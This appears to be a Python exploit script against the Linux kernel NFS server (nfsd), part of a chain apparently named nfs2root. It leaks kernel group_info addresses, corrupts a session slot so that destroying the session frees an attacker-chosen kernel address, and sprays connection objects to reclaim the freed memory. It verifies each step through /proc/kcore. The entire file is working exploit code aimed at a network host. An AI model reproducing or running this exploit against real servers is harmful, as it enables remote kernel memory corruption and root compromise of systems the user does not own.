#!/usr/bin/env python3
"""probe_free_gi.py -- arbitrary kfree of a kmalloc-64 group_info chunk.

1. leak a real 14-gid group_info address G from a bait session (V1, never
   destroyed: its corrupted slot points at the read-only IDT page);
2. corrupt one slot of a second session (V2) with a tag that sets
   cr_group_info = 0 and cr_principal = G, then DESTROY V2 so that
   free_svc_cred() executes exactly kfree(G);
3. spray conns and check with /proc/kcore whether G is now an nfsd4_conn.

usage: sudo python3 probe_free_gi.py [host] [port] [conns]
"""
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import nfs2root_final as F                        # noqa: E402
from kcore import KCore                           # noqa: E402

OP_DESTROY = 44


def free_tag(target):
    """Tag that lands on the neighbour slot's svc_cred: tag X == cred X-1."""
    t = bytearray(64)
    struct.pack_into("<Q", t, 9, 0)               # cr_group_info = 0
    struct.pack_into("<Q", t, 33, target)         # cr_principal = target
    return bytes(t)


def conn_ok(kc, addr):
    try:
        raw = kc.read(addr, 0x40)
    except ValueError:
        return None
    xp = struct.unpack_from("<Q", raw, 0x10)[0]
    ses = struct.unpack_from("<Q", raw, 0x30)[0]
    cb = struct.unpack_from("<Q", raw, 0x28)[0]
    flags = raw[0x38]
    if not (F.HLO <= xp < F.HHI and F.HLO <= ses < F.HHI):
        return None
    if not (F.MODLO <= cb < F.MODHI) or flags > 3:
        return None
    return dict(xp=xp, ses=ses, cb=cb, flags=flags)


def main():
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:
        pass
    host = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
    nconn = int(sys.argv[3]) if len(sys.argv) > 3 else 128

    nf = F.NFS(host, port)
    owner = b"freegi-" + os.urandom(6).hex().encode()
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(owner) + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    r = nf.call(F.compound(b"", [F.create_session(clid, 1, F.CACHED, 4)]))
    st, ops = F.walk(r)
    carrier = r[ops[0][2]:ops[0][2] + 16]
    csa = [1]
    sq = [0]

    def create(sl):
        csa[0] += 1
        r = nf.call(F.compound(b"", [F.create_session(clid, csa[0], F.CACHED, sl)]))
        st, o = F.walk(r)
        if not o or o[0][1]:
            raise RuntimeError("CREATE_SESSION(%d) failed (%s)" % (sl, st))
        return r[o[0][2]:o[0][2] + 16]

    # ---- V1: bait, 84 slots primed with distinct 14-gid creds
    v1 = create(84)
    for i in range(84):
        F.CRED[0] = (1000 + i, [200 + 14 * i + k for k in range(14)],
                     ("g%03d" % i).encode())
        nf.call(F.compound(b"", [F.sequence(v1, 1, 1, i)]), F.AUTH_UNIX)
    F.CRED[0] = None
    got = F.leak_once(nf, v1, 4, 2, 3, True)
    if not got:
        print("[!] leak failed"); return 3
    blob = got[1]
    kc = KCore()
    cands = []
    for o in range(0, len(blob) - 24):
        uid = struct.unpack_from("<I", blob, o)[0]
        if not (1000 <= uid < 1100):
            continue
        if struct.unpack_from("<I", blob, o + 4)[0] != 0:
            continue
        if struct.unpack_from("<I", blob, o + 16)[0] != F.AUTH_UNIX:
            continue
        cands.append((uid, struct.unpack_from("<Q", blob, o + 8)[0]))
    print("[*] leaked creds: %d" % len(cands))
    g = None
    for uid, p in cands:
        try:
            usage, ngroups = struct.unpack_from("<iI", kc.read(p, 8), 0)
        except ValueError:
            continue
        if 1 <= usage < 100 and ngroups == 14:
            g = p
            print("[*] target group_info %#x (uid=%d usage=%d ngroups=14)"
                  % (p, uid, usage))
            break
    if g is None:
        print("[!] no verified 14-gid group_info in the window"); return 3

    # ---- V2: corrupt one slot with cr_principal = G, cr_group_info = 0
    # V2 gets 84 slots so both slot pages are exclusively its own objects:
    # the corrupted neighbour is then a V2 slot and DESTROY frees it.
    v2 = create(84)
    for j in range(84):
        nf.call(F.compound(b"", [F.sequence(v2, 1, 0, j)]), F.AUTH_NULL)
    st = F.walk(nf.call(F.compound(free_tag(g), [F.sequence(v2, 2, 1, 1)]),
                        F.AUTH_NULL))[0]
    print("[*] corruption request status=%s" % st)
    r = nf.call(F.compound(b"", [F.p32(OP_DESTROY) + v2]))
    st = F.walk(r)[0]
    print("[*] DESTROY V2 -> %s" % ("none" if st is None else hex(st)))
    try:
        after = kc.read(g, 16)
        print("[*] target after kfree: %s" % after.hex(" "))
    except ValueError as e:
        print("[*] target unreadable after free: %s" % e)

    # ---- conn spray over fresh transports
    socks = []
    for _ in range(nconn):
        try:
            s = F.NFS(host, port)
            sq[0] += 1
            rr = s.call(F.compound(b"", [F.sequence(carrier, sq[0], 0, 0)]))
            st, o = F.walk(rr)
            if st != 0 or not o or o[0][1]:
                s.s.close(); continue
            socks.append(s)
        except OSError:
            break
    print("[*] sprayed %d conns" % len(socks))
    c = conn_ok(kc, g)
    if c:
        print("[+] target %#x is now a live nfsd4_conn: xprt=%#x session=%#x cb=%#x"
              % (g, c["xp"], c["ses"], c["cb"]))
        return 0
    try:
        raw = kc.read(g, 0x40)
        print("[-] target is not a conn: %s" % raw[:32].hex(" "))
    except ValueError:
        print("[-] target unreadable")
    return 5


if __name__ == "__main__":
    sys.exit(main())
